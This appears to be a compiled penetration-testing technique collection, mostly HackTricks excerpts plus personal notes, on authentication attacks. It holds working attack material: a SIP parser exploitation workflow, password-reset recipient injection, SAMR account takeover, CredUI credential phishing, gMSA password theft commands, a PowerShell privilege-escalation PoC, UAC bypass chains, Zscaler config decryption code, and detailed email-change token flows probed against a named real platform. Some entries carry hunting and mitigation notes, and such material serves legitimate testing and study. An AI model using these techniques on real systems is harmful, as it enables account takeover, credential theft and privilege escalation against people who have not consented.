# Authentication — Techniques

72 step-by-step write-ups.

## OpSec Tips

**Target:** N/A (reference: HACKTRICKS)

1. **Atomic overwrite** – write a complete library to a temporary file and rename it into place to avoid leaving a partially written authentication module.
2. A path such as `/usr/bin/.dbus.log` was observed in Unit 42's AuthDoor analysis, so it is also a useful hunting indicator.
3. Preserve the entry points expected by the PAM stack (for example, `pam_sm_authenticate` and `pam_sm_setcred`) so other management operations continue to work.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Basic information

**Target:** N/A (reference: HACKTRICKS)

SIP (Session Initiation Protocol) is a **signaling and call control protocol** widely used for establishing, modifying, and terminating multimedia sessions, including voice, video, and instant messaging, over IP networks. Developed by the **Internet Engineering Task Force (IETF)**, SIP is defined in **RFC 3261** and has become the de facto standard for VoIP and unified communications.

Some key features of SIP include:

1. **Text-based Protocol**: SIP is a text-based protocol, which makes it human-readable and easier to debug. It is based on a request-response model, similar to HTTP, and uses methods like INVITE, ACK, BYE, and CANCEL for controlling call sessions.
2. **Scalability and Flexibility**: SIP is highly scalable and can be used in small-scale deployments as well as large enterprise and carrier-grade environments. It can be easily extended with new features, making it adaptable to various use cases and requirements.
3. **Interoperability**: SIP's widespread adoption and standardization ensure better interoperability between different devices, applications, and service providers, promoting seamless communication across various platforms.
4. **Modular Design**: SIP works with other protocols like **RTP (Real-time Transport Protocol)** for media transmission and **SDP (Session Description Protocol)** for describing multimedia sessions. This modular design allows for greater flexibility and compatibility with different media types and codecs.
5. **Proxy and Redirect Servers**: SIP can use proxy and redirect servers to facilitate call routing and provide advanced features like call forwarding, call transfer, and voicemail services.
6. **Presence and Instant Messaging**: SIP is not limited to voice and video communication. It also supports presence and instant messaging, enabling a wide range of unified communication applications.

Despite its many advantages, SIP can be complex to configure and manage, particularly when dealing with NAT traversal and firewall issues. However, its versatility, scalability, and extensive support across the industry make it a popular choice for VoIP and multimedia communication.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## SIP methods

**Target:** N/A (reference: HACKTRICKS)

The core SIP methods defined in **RFC 3261** include:

1. **INVITE**: Used to **initiate a new session (call)** or modify an existing one. The INVITE method carries the session description (typically using SDP) to inform the recipient about the details of the proposed session, such as media types, codecs, and transport protocols.
2. **ACK**: Sent to **confirm the receipt** of a final response to an INVITE request. The ACK method ensures the reliability of INVITE transactions by providing end-to-end acknowledgement.
3. **BYE**: Used to **terminate an established session (call)**. The BYE method is sent by either party in the session to indicate that they wish to end the communication.
4. **CANCEL**: Sent to **cancel a pending INVITE** request before the session is established. The CANCEL method allows the sender to abort an INVITE transaction if they change their mind or if there is no response from the recipient.
5. **OPTIONS**: Used to **query the capabilities of a SIP server or user agent**. The OPTIONS method can be sent to request information about supported methods, media types, or other extensions without actually establishing a session.
6. **REGISTER**: Used by a user agent to **register its current location with a SIP registrar server**. The REGISTER method helps in maintaining an up-to-date mapping between a user's SIP URI and their current IP address, enabling call routing and delivery.

> [!WARNING]
> A caller does **not need to use `REGISTER`** to call another party.\
> The caller may nevertheless need to authenticate before sending an **`INVITE`**, or the server will return **`401 Unauthorized`**.

In addition to these core methods, there are **several SIP extension methods** defined in other RFCs, such as:

1. **SUBSCRIBE**: Defined in RFC 6665, the SUBSCRIBE method is used to **request notifications** about the state of a specific resource, such as a user's presence or call status.
2. **NOTIFY**: Also defined in RFC 6665, the NOTIFY method is sent by a server to **inform a subscribed user agent** about changes in the state of a monitored resource.
3. **REFER**: Defined in RFC 3515, the REFER method is used to **request that the recipient performs a transfer or refers to a third party**. This is typically used for **call transfer** scenarios.
4. **MESSAGE**: Defined in RFC 3428, the MESSAGE method is used to **send instant messages between SIP user agents**, enabling text-based communication within the SIP framework.
5. **UPDATE**: Defined in RFC 3311, the UPDATE method allows **modifying a session without affecting the state of the existing dialog**. This is useful for updating session parameters, such as codecs or media types, during an ongoing call.
6. **PUBLISH**: Defined in RFC 3903, the PUBLISH method is used by a user agent to **publish event state information to a server**, making it available to other interested parties.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## SIP INVITE Example

**Target:** N/A (reference: HACKTRICKS)

```
INVITE sip:jdoe@example.com SIP/2.0
Via: SIP/2.0/UDP pc33.example.com;branch=z9hG4bK776asdhds
Max-Forwards: 70
To: John Doe <sip:jdoe@example.com>
From: Jane Smith <sip:jsmith@example.org>;tag=1928301774
Call-ID: a84b4c76e66710
CSeq: 314159 INVITE
Contact: <sip:jsmith@pc33.example.com>
User-Agent: ExampleSIPClient/1.0
Allow: INVITE, ACK, CANCEL, OPTIONS, BYE, REFER, NOTIFY, MESSAGE, SUBSCRIBE, INFO
Content-Type: application/sdp
Content-Length: 142

v=0
o=jsmith 2890844526 2890842807 IN IP4 pc33.example.com
s=-
c=IN IP4 pc33.example.com
t=0 0
m=audio 49170 RTP/AVP 0
a=rtpmap:0 PCMU/8000
```

Each Param Explained

1. **Request-Line**: `INVITE sip:jdoe@example.com SIP/2.0` - This line indicates the method (INVITE), the request URI (sip:[jdoe@example.com](mailto:jdoe@example.com)), and the SIP version (SIP/2.0).
2. **Via**: `Via: SIP/2.0/UDP pc33.example.com;branch=z9hG4bK776asdhds` - The Via header specifies the transport protocol (UDP) and the client's address (pc33.example.com). The "branch" parameter is used for loop detection and transaction matching.
3. **Max-Forwards**: `Max-Forwards: 70` - This header field limits the number of times the request can be forwarded by proxies to avoid infinite loops.
4. **To**: `To: John Doe <sip:jdoe@example.com>` - The To header specifies the recipient of the call, including their display name (John Doe) and SIP URI (sip:[jdoe@example.com](mailto:jdoe@example.com)).
5. **From**: `From: Jane Smith <sip:jsmith@example.org>;tag=1928301774` - The From header specifies the sender of the call, including their display name (Jane Smith) and SIP URI (sip:[jsmith@example.org](mailto:jsmith@example.org)). The "tag" parameter is used to uniquely identify the sender's role in the dialog.
6. **Call-ID**: `Call-ID: a84b4c76e66710` - The Call-ID header uniquely identifies a call session between two user agents.
7. **CSeq**: `CSeq: 314159 INVITE` - The CSeq header contains a sequence number and the method used in the request. It's used to match responses to requests and detect out-of-order messages.
8. **Contact**: `Contact: <sip:jsmith@pc33.example.com>` - The Contact header provides a direct route to the sender, which can be used for subsequent requests and responses.
9. **User-Agent**: `User-Agent: ExampleSIPClient/1.0` - The User-Agent header provides information about the software or hardware of the sender, including its name and version.
10. **Allow**: `Allow: INVITE, ACK, CANCEL, OPTIONS, BYE, REFER, NOTIFY, MESSAGE, SUBSCRIBE, INFO` - The Allow header lists the SIP methods supported by the sender. This helps the recipient understand which methods can be used during the communication.
11. **Content-Type**: `Content-Type: application/sdp` - The Content-Type header specifies the media type of the message body, in this case, SDP (Session Description Protocol).
12. **Content-Length**: `Content-Length: 142` - The Content-Length header indicates the size of the message body in bytes.
13. **Message Body**: The message body contains the SDP session description, which includes information about the media types, codecs, and transport protocols for the proposed session.

- `v=0` - Protocol version (0 for SDP)
- `o=jsmith 2890844526 2890842807 IN IP4 pc33.example.com` - Originator and session identifier
- `s=-` - Session name (a single hyphen indicates no session name)
- `c=IN IP4 pc33.example.com` - Connection information (network type, address type, and address)
- `t=0 0` - Timing information (start and stop times, 0 0 means the session is not bounded)
- `m=audio 49170 RTP/AVP 0` - Media description (media type, port number, transport protocol, and format list). In this case, it specifies an audio stream using RTP/AVP (Real-time Transport Protocol / Audio Video Profile) and format 0 (PCMU/8000).
- `a=rtpmap:0 PCMU/8000` - Attribute mapping the format (0) to the codec (PCMU) and its clock rate (8000 Hz).
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## SIP REGISTER Example

**Target:** N/A (reference: HACKTRICKS)

The REGISTER method is used in Session Initiation Protocol (SIP) to allow a user agent (UA), such as a VoIP phone or a softphone, to **register its location with a SIP registrar server**. This process lets the server know **where to route incoming SIP requests destined for the registered user**. The registrar server is usually part of a SIP proxy server or a dedicated registration server.

Here's a detailed example of the SIP messages involved in a REGISTER authentication process:

1. Initial **REGISTER** request from UA to the registrar server:

```yaml
REGISTER sip:example.com SIP/2.0
Via: SIP/2.0/UDP 192.168.1.100:5060;branch=z9hG4bK776asdhds
Max-Forwards: 70
From: Alice <sip:alice@example.com>;tag=565656
To: Alice <sip:alice@example.com>
Call-ID: 1234567890@192.168.1.100
CSeq: 1 REGISTER
Contact: <sip:alice@192.168.1.100:5060>;expires=3600
Expires: 3600
Content-Length: 0
```

This initial REGISTER message is sent by the UA (Alice) to the registrar server. It includes important information such as the desired registration duration (Expires), the user's SIP URI (sip:[alice@example.com](mailto:alice@example.com)), and the user's contact address (sip:alice@192.168.1.100:5060).

2. **401 Unauthorized** response from the registrar server:

```
SIP/2.0 401 Unauthorized
Via: SIP/2.0/UDP 192.168.1.100:5060;branch=z9hG4bK776asdhds
From: Alice <sip:alice@example.com>;tag=565656
To: Alice <sip:alice@example.com>;tag=7878744
Call-ID: 1234567890@192.168.1.100
CSeq: 1 REGISTER
WWW-Authenticate: Digest realm="example.com", nonce="abcdefghijk", algorithm=MD5, qop="auth"
Content-Length: 0
```

The registrar server responds with a "401 Unauthorized" message, which includes a "WWW-Authenticate" header. This header contains information required for the UA to authenticate itself, such as the **authentication realm, nonce, and algorithm**.

3. REGISTER request **with authentication credentials**:

```vbnet
REGISTER sip:example.com SIP/2.0
Via: SIP/2.0/UDP 192.168.1.100:5060;branch=z9hG4bK776asdhds
Max-Forwards: 70
From: Alice <sip:alice@example.com>;tag=565656
To: Alice <sip:alice@example.com>
Call-ID: 1234567890@192.168.1.100
CSeq: 2 REGISTER
Contact: <sip:alice@192.168.1.100:5060>;expires=3600
Expires: 3600
Authorization: Digest username="alice", realm="example.com", nonce="abcdefghijk", uri="sip:example.com", response="65a8e2285879283831b664bd8b7f14d4", algorithm=MD5, cnonce="lmnopqrst", qop=auth, nc=00000001
Content-Length: 0
```

The UA sends another REGISTER request, this time including the **"Authorization" header with the necessary credentials, such as the username, realm, nonce, and a response value** calculated using the provided information and the user's password.

This is how the **Authorization response** is calculated:

```python
import hashlib

def calculate_sip_md5_response(username, password, realm, method, uri, nonce, nc, cnonce, qop):
    # 1. Calculate HA1 (concatenation of username, realm, and password)
    ha1_input = f"{username}:{realm}:{password}"
    ha1 = hashlib.md5(ha1_input.encode()).hexdigest()

# 2. Calculate HA2 (concatenation of method and uri)
    ha2_input = f"{method}:{uri}"
    ha2 = hashlib.md5(ha2_input.encode()).hexdigest()

# 3. Calculate the final response value (concatenation of h1, stuff and h2)
    response_input = f"{ha1}:{nonce}:{nc}:{cnonce}:{qop}:{ha2}"
    response = hashlib.md5(response_input.encode()).hexdigest()

return response

# Example usage
username = "alice"
password = "mysecretpassword"
realm = "example.com"
method = "REGISTER"
uri = "sip:example.com"
nonce = "abcdefghijk"
nc = "00000001"
cnonce = "lmnopqrst"
qop = "auth"

response = calculate_sip_md5_response(username, password, realm, method, uri, nonce, nc, cnonce, qop)
print(f"MD5 response value: {response}")
```

4. **Successful registration** response from the registrar server:

```yaml
SIP/2.0 200 OK
Via: SIP/2.0/UDP 192.168.1.100:5060;branch=z9hG4bK776asdhds
From: Alice <sip:alice@example.com>;tag=565656
To: Alice <sip:alice@example.com>;tag=7878744
Call-ID: 1234567890@192.168.1.100
CSeq: 2 REGISTER
Contact: <sip:alice@192.168.1.100:5060>;expires=3600
Expires: 3600
Content-Length: 0
```

After the registrar server verifies the provided credentials, **it sends a "200 OK" response to indicate that the registration was successful**. The response includes the registered contact information and the expiration time for the registration. At this point, the user agent (Alice) is successfully registered with the SIP registrar server, and incoming SIP requests for Alice can be routed to the appropriate contact address.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Practical exploitation workflow for SIP/SDP parser bugs

**Target:** N/A (reference: HACKTRICKS)

1. **Confirm the feature gate**: look for device/PBX options enabling ICE, TURN, STUN, SRTP negotiation, video, or vendor extensions.
2. **Trigger the parser with a valid SIP envelope** so the malformed field reaches the deep protocol helper instead of being rejected by superficial syntax checks.
3. **Measure the exact overwrite layout** from the field prefix to the saved return state (`pc`/`lr` on ARM, `rip` on x86_64).
4. **Run `checksec` / inspect mitigations** to decide between shellcode, ret2libc, or a full ROP chain.
5. If **NX** is enabled and the main binary is non-PIE but loaded at addresses containing **NUL bytes**, check `/proc/<pid>/maps` for **shared libraries mapped at stable non-null bases** and pivot the ROP chain there instead of using low-address gadgets from the main binary.

> [!TIP]
> Text-based protocol exploit development is often constrained by forbidden bytes (`0x00`, `\r`, `\n`, separators such as `:` or space). When choosing gadgets or fake arguments, validate that the full address encoding survives the parser and any tokenization step.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Client-side authentication & authorization bypass in SPAs

**Target:** N/A (reference: HACKTRICKS)

Some applications only protect routes/actions in the **frontend** (route guards, hidden buttons, `localStorage` / `sessionStorage`, feature flags, or JSON fields such as `role`, `groups`, `is_active`, `PluginId`, `TimeoutStatus`). If the **backend APIs don't re-check authentication and authorization**, you can often unlock the whole UI or perform the action directly.

Quick workflow:

1. **Read the JS bundle** (`main.js`, chunks, source maps) and search for `authRequired`, `beforeEach`, `isUserLoggedIn`, `localStorage`, `sessionStorage`, `userInfo`, `token`, `exp`, `role`, `groups`, `is_active`, `PluginId`, `TimeoutStatus`.
2. **Locate the trust boundary**: identify whether the SPA only checks that a storage key exists, a date is in the future, or a JSON field is truthy.
3. **Forge the expected state** in DevTools or intercept proxy traffic to modify the relevant response fields.
4. **Validate impact server-side** by performing the hidden action or calling the API directly. If the server accepts it, this is a real auth/authz bypass, not just a cosmetic UI issue.

Common patterns:

- **Storage-only login check**: if `isUserLoggedIn()` only checks `localStorage.getItem("token")` and whether `tokenExpiry` is in the future, set both values manually and reload.
- **JWT-like parsing without verification**: if frontend code only splits `token` on `.`, base64url-decodes the payload, and reads claims like `_id` or `exp`, any syntactically valid JWT-like value with the expected claims may satisfy the SPA unless the backend verifies it.
- **Truthy-object resolver**: if a route resolver only checks `if (userInfo)`, `sessionStorage.setItem("userInfo", JSON.stringify({}))` is often enough because `{}` is valid JSON and truthy.
- **Response-driven authorization**: intercept endpoints such as `GetSessionInfo` / `GetNotifications` and replace `null` / `false` values in fields like `Groups`, `PluginId`, or `UserCanUpdate*`; also try removing logout indicators such as `"TimeoutStatus":"Timeout"`.
- **UI-only privilege flags**: flip booleans such as `is_active`, `canEdit`, `isAdmin`, or feature flags in profile/account responses to reveal hidden functionality, then try the newly exposed write action.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## **Password Reset By Manipulating Email Parameter**

**Target:** N/A (reference: HACKTRICKS)

1. Add attacker email as second parameter using &
2. Add attacker email as second parameter using %20
3. Add attacker email as second parameter using |
4. Add attacker email as second parameter using cc
5. Add attacker email as second parameter using bcc
6. Add attacker email as second parameter using ,
7. Add attacker email as second parameter in json array
8. Convert a normal form submission to JSON and try nested arrays/objects (some frameworks type-coerce a single-recipient field into multiple recipients)
9. Try framework-specific multi-value formats
10. Also try comma-separated values inside a single string (`victim@mail.tld,attacker@mail.tld`) and content-type conversions (`x-www-form-urlencoded` -> JSON, `multipart/form-data` -> JSON) because some mailers or validators split recipients late in the pipeline.
11. **Mitigation Steps**:
12. Properly parse and validate email parameters server-side.
13. Reject arrays / repeated parameters when a single recipient is expected.
14. Cast the final recipient to a string before passing it to the mailer and re-validate after any normalization step.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Identify and Take Over "Password must change at next logon" Accounts (SAMR)

**Target:** N/A (reference: HACKTRICKS)

1. Enumerate users (RID brute via SAMR) to build the target list:
2. Spray an empty password and keep going on hits to capture accounts that must change at next logon:
3. For each hit, change the password over SAMR with NetExec’s module (no old password needed when "must change" is set):
4. Ensure your host clock is in sync with the DC before Kerberos-based operations: `sudo ntpdate <dc_fqdn>`.
5. A [+] without (Pwn3d!) in some modules (e.g., RDP/WinRM) means the creds are valid but the account lacks interactive logon rights.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## CredUI Prompt Abuse From the Victim Session

**Target:** N/A (reference: HACKTRICKS)

Once you can execute **inside the victim's interactive desktop** (for example via **Shadow RDP** or **a scheduled task running as that user**), you can display a **real Windows credential prompt** using CredUI APIs and harvest credentials entered by the victim.

Relevant APIs:

- `CredUIPromptForWindowsCredentials`
- `CredUnPackAuthenticationBuffer`

Typical flow:

1. Spawn a binary in the victim session.
2. Display a domain-authentication prompt that matches the current domain branding.
3. Unpack the returned auth buffer.
4. Validate the provided credentials and optionally keep prompting until valid credentials are entered.

This is useful for **on-host phishing** because the prompt is rendered by standard Windows APIs instead of a fake HTML form.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Requesting a PFX In the Victim Context

**Target:** N/A (reference: HACKTRICKS)

The same **scheduled-task-as-user** primitive can be used to request a **certificate/PFX as the logged-on victim**. That certificate can later be used for **AD authentication** as that user, avoiding password theft entirely.

High-level flow:

1. Gain **local admin** on a host where the victim is logged on.
2. Run enrollment/export logic as the victim using a **scheduled task**.
3. Export the resulting **PFX**.
4. Use the PFX for PKINIT / certificate-based AD authentication.

See the AD CS pages for follow-up abuse:
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Abusing ACL chaining to read gMSA managed password (GenericAll -> ReadGMSAPassword)

**Target:** N/A (reference: HACKTRICKS)

In many environments, low-privileged users can pivot to gMSA secrets without DC compromise by abusing misconfigured object ACLs:

- A group you can control (e.g., via GenericAll/GenericWrite) is granted `ReadGMSAPassword` over a gMSA.
- By adding yourself to that group, you inherit the right to read the gMSA’s `msDS-ManagedPassword` blob over LDAP and derive usable NTLM credentials.

Typical workflow:

1) Discover the path with BloodHound and mark your foothold principals as Owned. Look for edges like:
   - GroupA GenericAll -> GroupB; GroupB ReadGMSAPassword -> gMSA

2) Add yourself to the intermediate group you control (example with bloodyAD):

```bash
bloodyAD --host <DC.FQDN> -d <domain> -u <user> -p <pass> add groupMember <GroupWithReadGmsa> <user>
```

3) Read the gMSA managed password via LDAP and derive the NTLM hash. NetExec automates the extraction of `msDS-ManagedPassword` and conversion to NTLM:

```bash
# Shows PrincipalsAllowedToReadPassword and computes NTLM automatically
netexec ldap <DC.FQDN> -u <user> -p <pass> --gmsa
# Account: mgtsvc$  NTLM: edac7f05cded0b410232b7466ec47d6f
```

4) Authenticate as the gMSA using the NTLM hash (no plaintext needed). If the account is in Remote Management Users, WinRM will work directly:

```bash
# SMB / WinRM as the gMSA using the NT hash
netexec smb   <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
netexec winrm <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
```

Notes:
- LDAP reads of `msDS-ManagedPassword` require sealing (e.g., LDAPS/sign+seal). Tools handle this automatically.
- gMSAs are often granted local rights like WinRM; validate group membership (e.g., Remote Management Users) to plan lateral movement.
- If you only need the blob to compute the NTLM yourself, see MSDS-MANAGEDPASSWORD_BLOB structure.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Administrator Protection (preview) drive-letter hijack via per-logon-session DOS device map

**Target:** N/A (reference: HACKTRICKS)

> [!NOTE]
> As of August 2026, Microsoft still documents Administrator Protection as an **Insider preview**: the October 2025 rollout was reverted and is planned for a later date. Confirm that **Admin Approval Mode with Administrator protection** is actually enabled and the device has been rebooted before testing these chains; a stock 25H2 version string alone does not prove the feature is active.

For the full `RAiLaunchAdminProcess` / UIAccess attack surface on Windows 11 25H2 preview builds, check the dedicated page:

Windows 11 25H2 “Administrator Protection” uses shadow-admin tokens with per-session `\Sessions\0\DosDevices/<LUID>` maps. The directory is created lazily by `SeGetTokenDeviceMap` on first `\??` resolution. If the attacker impersonates the shadow-admin token only at **SecurityIdentification**, the directory is created with the attacker as **owner** (inherits `CREATOR OWNER`), allowing drive-letter links that take precedence over `\GLOBAL??`.

**Steps:**

1. From a low-privileged session, call `RAiProcessRunOnce` to spawn a promptless shadow-admin `runonce.exe`.
2. Duplicate its primary token to an **identification** token and impersonate it while opening `\??` to force creation of `\Sessions\0\DosDevices/<LUID>` under attacker ownership.
3. Create a `C:` symlink there pointing to attacker-controlled storage; subsequent filesystem accesses in that session resolve `C:` to the attacker path, enabling DLL/file hijack without a prompt.

**PowerShell PoC (NtObjectManager):**
```powershell
$pid = Invoke-RAiProcessRunOnce
$p = Get-Process -Id $pid
$t = Get-NtToken -Process $p
$id = New-NtTokenDuplicate -Token $t -ImpersonationLevel Identification
Invoke-NtToken $id -ImpersonationLevel Identification { Get-NtDirectory "\??" | Out-Null }
$auth = Get-NtTokenId -Authentication -Token $id
New-NtSymbolicLink "\Sessions\0\DosDevices/$auth/C:" "\??\\C:\\Users\\attacker\\loot"
```

On preview hosts, Administrator Protection records approvals and failures as ETW events **15031** and **15032** under the `Microsoft-Windows-LUA` provider. The events include the requester SID, application path, outcome, managed administrator account, and authentication method, so repeated exploit attempts or failed UI driving are not telemetry-free.

```cmd
logman start AdminProtectionTrace -p {93c05d69-51a3-485e-877f-1806a8731346} -ets
rem reproduce the elevation attempt
logman stop AdminProtectionTrace -ets
```
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Local RPC + reusable debug object

**Target:** N/A (reference: HACKTRICKS)

The AppInfo local RPC interface `201ef99a-7fa0-444c-9399-19ba84f12a1a` can create a process with debugging enabled. Processes debug-created on the same thread share the thread's debug object; a creation debug event carries a full-access process handle even when the RPC result itself grants only limited access. This turns debug-object reuse into a UAC primitive for a medium-integrity member of the Administrators group.

A practical chain is:

1. Call the local RPC method (directly or through `NdrAsyncClientCall`) to create a non-elevated sacrificial process with debugging enabled.
2. Query `ProcessDebugObjectHandle` with `NtQueryInformationProcess`, detach it with `NtRemoveProcessDebug`, retain the object, and terminate the sacrificial process.
3. Use the same RPC interface to create a trusted auto-elevated process, then associate the saved object with the calling thread through `DbgUiSetThreadDebugObject`.
4. Call `WaitForDebugEvent` and take the `CREATE_PROCESS_DEBUG_EVENT` process handle; duplicate it with `NtDuplicateObject` before continuing.
5. Supply the duplicated handle to `UpdateProcThreadAttribute(PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, ...)` and launch the payload with an extended startup-info structure. This both reuses the elevated process context and gives the child a trusted-looking parent relationship.

Hunt for the short sequence rather than only the auto-elevated binary: local AppInfo RPC process creation, `ProcessDebugObjectHandle` queries, debugger detach/reattach, an immediate creation-debug event, handle duplication, and a child whose recorded parent does not match the process that performed the creation APIs.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Your own bypass - Basic UAC bypass methodology

**Target:** N/A (reference: HACKTRICKS)

If you take a look at **UACME** you will notice that **many UAC bypasses abuse DLL hijacking** (often by making an elevated binary load an attacker-controlled DLL from a writable path). [Read this to learn how to find a DLL hijacking vulnerability](../windows-local-privilege-escalation/dll-hijacking/index.html).

1. Find a binary that will **autoelevate** (check that when it is executed it runs in a high integrity level).
2. With procmon find "**NAME NOT FOUND**" events that can be vulnerable to **DLL Hijacking**.
3. You probably will need to **write** the DLL inside some **protected paths** (like C:\Windows\System32) were you don't have writing permissions. You can bypass this using:
   1. **wusa.exe**: Windows 7,8 and 8.1. It allows to extract the content of a CAB file inside protected paths (because this tool is executed from a high integrity level).
   2. **IFileOperation**: Windows 10.
4. Prepare a **script** to copy your DLL inside the protected path and execute the vulnerable and autoelevated binary.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Case Study: Zscaler Client Connector – Custom Entropy Derived From SID

**Target:** N/A (reference: HACKTRICKS)

Zscaler Client Connector stores several configuration files under `C:\ProgramData\Zscaler` (e.g. `config.dat`, `users.dat`, `*.ztc`, `*.mtt`, `*.mtc`, `*.mtp`).  Each file is encrypted with **DPAPI (Machine scope)** but the vendor supplies **custom entropy** that is *calculated at runtime* instead of being stored on disk.

The entropy is rebuilt from two elements:

1. A hard-coded secret embedded inside `ZSACredentialProvider.dll`.
2. The **SID** of the Windows account the configuration belongs to.

The algorithm implemented by the DLL is equivalent to:

```csharp
byte[] secret = Encoding.UTF8.GetBytes(HARDCODED_SECRET);
byte[] sid    = Encoding.UTF8.GetBytes(CurrentUserSID);

// XOR the two buffers byte-by-byte
byte[] tmp = new byte[secret.Length];
for (int i = 0; i < secret.Length; i++)
    tmp[i] = (byte)(sid[i] ^ secret[i]);

// Split in half and XOR both halves together to create the final entropy buffer
byte[] entropy = new byte[tmp.Length / 2];
for (int i = 0; i < entropy.Length; i++)
    entropy[i] = (byte)(tmp[i] ^ tmp[i + entropy.Length]);
```

Because the secret is embedded in a DLL that can be read from disk, **any local attacker with SYSTEM rights can regenerate the entropy for any SID** and decrypt the blobs offline:

```csharp
byte[] blob = File.ReadAllBytes(@"C:\ProgramData\Zscaler\<SID>++config.dat");
byte[] clear = ProtectedData.Unprotect(blob, RebuildEntropy(secret, sid), DataProtectionScope.LocalMachine);
Console.WriteLine(Encoding.UTF8.GetString(clear));
```

Decryption yields the complete JSON configuration, including every **device posture check** and its expected value – information that is very valuable when attempting client-side bypasses.

> TIP: the other encrypted artefacts (`*.mtt`, `*.mtp`, `*.mtc`, `*.ztc`) are protected with DPAPI **without** entropy (`16` zero bytes). They can therefore be decrypted directly with `ProtectedData.Unprotect` once SYSTEM privileges are obtained.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Mint fresh email verify tokens via account emailchangereques 1791901255

**Target:** N/A (reference: LEARNED)

Goal: obtain a fresh email-verify/email-change token on demand against Okta-fronted account platforms (tested: account.mongodb.com) to probe token binding, replay, and cross-account use.
Why the obvious path is blocked: registration verify tokens are single-use (first GET returns 303 verificationStatus=verified, replay -> 200 SPA shell) and the resend/status endpoints are gated (400 FORBIDDEN via /account/unauthed/email/verification/status). So mint a new token per probe instead of reusing a consumed one.
EASIEST path (proven): drive the SPA change-email UI - Login&Security -> Change Email Address -> Confirm Identity dialog (Send Code -> 6 OTP boxes) -> enter New Email -> Save Changes. The SPA mints the CURRENT factorId itself; the 'factorId' enrollment is bound to the account's current email and ROTATES whenever the email changes, so any hardcoded factorId from a previous session returns 400 NOT_FOUND after the change (observed: emf14fhdm7gKGEzZF298 worked pre-change, dead post-change).
API-level flow (authed session; ALL non-GET need X-CSRF-Token + X-CSRF-Time from GET /account/profile/params -> csrfToken/csrfTime, else 403 {}):
1. POST /account/profile/changeRequest/checkPassword {password} (form-urlencoded!) -> 400 MULTI_FACTOR_AUTH_REQUIRED (password accepted, MFA next); JSON body -> 415.
2. POST /account/profile/changeRequest/verifyFactor {factorId, factorType:"email"} -> 200, OTP emailed to account address. factorId must be the current enrollment (see rotation note above).
3. POST .../verifyFactor {factorId, passcode:<otp>} -> {accountTemporaryAuthTokenId}.
4. POST /account/profile/emailChangeRequest {newEmailAddress, accountTemporaryAuthTokenId} -> 200 {created,newEmailAddress}; pending change created and a verify email goes to newEmailAddress containing /account/verify/email/{email}/{token}/redirect?state=isEmailChange=true. A second Request-to-Change notice ALSO arrives at the OLD address.
5. Consume the link sessionlessly via GET (curl -L --max-redirs 0): applies server-side ONLY when path email == pending newEmailAddress (else 200 SPA shell no-op), 303 -> /account/profile/info?verificationStatus=success&isEmailChange=true. Single pending record at a time; DELETE /account/profile/emailChangeRequest cancels.
Dead ends observed: verifyFactor/emailChangeRequest without CSRF headers -> 403 {}; checkPassword with JSON -> 415 (form only); changeRequest verifyFactor init is RATE_LIMITED (429) between uses (cooldown needed); stale factorId -> 400 NOT_FOUND after email change.
Outcome evidence: token bound to its target email - swapping in an unrelated account's email produced a no-op, the correct-email consume applied the change sessionlessly; 'state' param is a routing artifact (isEmailChange=true), not a privilege signal. Restored acct2 muni2b->muni2 via this exact flow 2026-10-13.
Root cause: N/A (reference technique, no target context)

---

## Pre 2fa vs post 2fa cookie comparison o2 vs o3 identical val

**Target:** N/A (reference: LEARNED)

USER-SUPPLIED TECHNIQUE - trust tier OBSERVED. Operational ladder:

1. Log in to the test account with Burp intercepting every request.
2. Record the cookie issued after entering the password but BEFORE completing 2FA (call it O2).
3. Complete 2FA successfully and compare the new cookie (O3) against O2.
4. If O2 == O3: submit an INCORRECT 2FA code on the test account and inspect the response/session handling.
5. Check whether the application accepts the pre-2FA token as a FULLY authenticated session despite the failed verification - probe actual authenticated operations with O2 (profile update, API-key create, account change family) rather than trusting a UI redirect.
6. If confirmed: document the evidence and report as a 2FA bypass (2FA enforced only as a client/UI gate for the post-login surface).

ALSO: test the same ladder on SIBLING SUBDOMAINS - the 2FA gate may be enforced on the main domain only, with subdomain login/redirect flows not carrying the requirement.

Related: the pre-2FA-cookie-leak variant and same-session two-flow confusion shapes live in the 2FA bypass battery note.
Root cause: N/A (reference technique, no target context)

---

## Mint fresh email-verify tokens via account emailChangeRequest (checkPassword -> verifyFactor OTP -> accountTem

**Target:** N/A (reference: own notes)

Goal: obtain a fresh email-verify/email-change token on demand against Okta-fronted account platforms (tested: account.mongodb.com) to probe token binding, replay, and cross-account use.
Why the obvious path is blocked: registration verify tokens are single-use (first GET returns 303 verificationStatus=verified, replay -> 200 SPA shell) and the resend/status endpoints are gated (400 FORBIDDEN via /account/unauthed/email/verification/status). So mint a new token per probe instead of reusing a consumed one.
Working flow (authed session; ALL non-GET need X-CSRF-Token + X-CSRF-Time from GET /account/profile/params -> csrfToken/csrfTime, else 403 {}):
1. POST /account/profile/changeRequest/checkPassword {password} -> 400 MULTI_FACTOR_AUTH_REQUIRED (password accepted, MFA next).
2. POST /account/profile/changeRequest/verifyFactor {factorId, factorType:"email"} -> 200, OTP emailed to account address.
3. POST .../verifyFactor {factorId, passcode:<otp>} -> {accountTemporaryAuthTokenId}.
4. POST /account/profile/emailChangeRequest {newEmailAddress, accountTemporaryAuthTokenId} -> 200 {created,newEmailAddress}; pending change created and a verify email goes to newEmailAddress containing /account/verify/email/{email}/{token}/redirect?state=isEmailChange=true.
